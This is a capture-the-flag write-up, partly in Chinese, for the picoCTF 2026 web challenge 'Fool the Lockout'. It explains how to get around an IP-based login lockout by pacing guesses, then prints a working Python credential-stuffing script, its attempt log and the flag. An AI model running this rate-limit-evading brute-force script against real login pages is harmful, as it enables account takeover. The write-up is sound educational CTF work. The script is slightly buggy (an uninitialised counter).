# Fool the Lockout

| Field | Value |
|---|---|
| **CTF / Event** | picoCTF 2026 |
| **Category** |  Web Exploitation|
| **Difficulty** | Medium |
| **Date Solved** | 2026-12-07 |
| **Tools Used** | python |

---

## 1. Challenge Description

Your friend is building a simple website with a login page.

To stop brute forcing and credential stuffing, they’ve added an IP-based rate limit: exceed the attempt threshold and your IP is blocked for a while. They’re convinced this makes guessing credentials impossible.

To test their defense, they’ve:

Created a dummy account with a random username–password pair from public credential lists.
Given you those username and password lists.
Shared the full source code.
Can you bypass the rate limit, log in, and capture the flag?

---

## 2. Recon

題目提供了 app.py 和登入頁面以及一份帳號密碼字典 creds-dump.txt。目標是從字典中找出有效的登入憑證。

但網站設有登入次數限制及鎖定機制，因此無法直接連續提交所有帳號密碼。

## 3. Analysis

首先根据題目觀察到它用 IP 來看檢測帳號密碼的錯誤次數跟測試速度，所以我就先在burp suite嘗試用`X-FORDWORD-FOR:` 來更改 IP，但發現行不通，於是我去看題目提供的原始碼。
```bash
MAX_REQUESTS = 10      # max failed attempts before a user is locked out
EPOCH_DURATION = 30     # timeframe for failed attempts (in seconds)
LOCKOUT_DURATION = 120      # duration a user will be locked out for (in seconds)
```

發現只要30秒內嘗試10次以內就不會被鎖定120秒，所以我們可以寫一個python腳本來自動攻擊。

---

## 4. Exploitation
 1. read account and password
 2. fill in respone
 3. chck respone if it's right
 4. if tried times till 9 then break for 30s
 5. new round

### 4.1 read account and password
```bash
# 1. read account and password
with open("CTF/creds-dump.txt", "r") as f:
    creds = f.readlines()
    for i in range(len(creds)):
        
        acc,pwd=creds[i].split(";")  
        pwd=pwd.replace("\n","")
```



### 4.2 fill in respone
```bash
# 2. fill in respone
data={
    "username":acc,
    "password":pwd
}
response=requests.post(url,data=data)
```

### 4.3 chck respone if it's right

```bash
# 3. chck respone if it's right
if(len(response.text)!=928):
    print(f"{acc} {pwd} success")
    break
print(f"{acc} {pwd} {len(response.text)} faild")
```

### 4.4 check tries times

```bash
# 4. check counter
counter+=1
if(counter==10): 
    time.sleep(31)
    counterer=0
```

### 4.5 final code

```bash
import requests
import time

# 1. read acc and password
# 2. fill in respone
# 3. chck respone if it's right
# 4. if tries time until 9 times then break for 30s
# 5. new round

url="http://xebec.cylabacademy.net:20786/login"

with open("CTF/creds-dump.txt", "r") as f:
    
    creds = f.readlines()
    for i in range(len(creds)):
     
        # 1. read acc and password
        acc,pwd=creds[i].split(";")  
        pwd=pwd.replace("\n","")
        
        # 2. fill in respone
        data={
            "username":acc,
            "password":pwd
        }
        response=requests.post(url,data=data)

        # 3. chck respone if it's right
        if(len(response.text)!=928):
            print(f"{acc} {pwd} success")
            break
        print(f"{acc} {pwd} {len(response.text)} faild")
        
        # 4. check counter
        counter+=1
        if(counter==10): 
            time.sleep(31)
            counter=0
```
Out put
<details>
```bash
rora winner1 928 faild
birendra rumble 928 faild
khalid sting 928 faild
stanislaw ming 928 faild
maged nimrod 928 faild
sigrid telephon 928 faild
alysse sutton 928 faild
emely tyrant 928 faild
cornel rodman 928 faild
shamira marion 928 faild
cymbre california 928 faild
romola steven 928 faild
leisa basketba 928 faild
goldie ferrari 928 faild
celia beatles 928 faild
kathrine tango 928 faild
adrianne iiiiii 928 faild
rebbecca core 928 faild
meridel bolton 928 faild
riva trent 928 faild
dorris sponge 928 faild
ngai ellie 928 faild
gwynn grizzly 928 faild
olenka london1 928 faild
vahe devilman 928 faild
germ bigguns 928 faild
bradwin doogie 928 faild
marinette pic\'s 928 faild
kori swimming 928 faild
leita 4you 928 faild
arzu calimero 928 faild
roanna trooper1 928 faild
meena tracy 928 faild
beryle zippy 928 faild
field sunflowe 928 faild
keaton hall 928 faild
amandine whatup 928 faild
cherise dean 928 faild
aidan gallaries 928 faild
medria locutus 928 faild
marga infinite 928 faild
triston kristina 928 faild
ljilyana carsten 928 faild
paulo chicks 928 faild
woodrow 14141414 928 faild
dacie diamond1 928 faild
evy sex4me 928 faild
amabelle fatty 928 faild
technical market 928 faild
celesta drive 928 faild
sherill icecube 928 faild
nadir vides 928 faild
ayesha necklace 928 faild
dolorita concorde 928 faild
linnet yaya 928 faild
clareta yankee1 928 faild
colm goblue 928 faild
felton divine 928 faild
tera mccabe 928 faild
bethan barber 928 faild
rohit berry 928 faild
cali assword 928 faild
faina choke 928 faild
saleem ella 928 faild
luelle bolitas 928 faild
emmey spanner 928 faild
carlyn kokoko 928 faild
sallyanne mordor 928 faild
my hotsex 928 faild
constantia budlight 928 faild
tenille lambert success
```
</details>

### 4.6 Flag Retrieval
最後登入帳號之後，就可以看到flag了。

---

## 5. Flag

```
academy{f00l_7h4t_l1m1t3r_183a66ba}
```

---

## 6. Lessons Learned

- 
-
-


---

## References

- https://medium.com/@CyberCracker27/sql-map1-picoctf-2026-write-up-d51eccd67d8f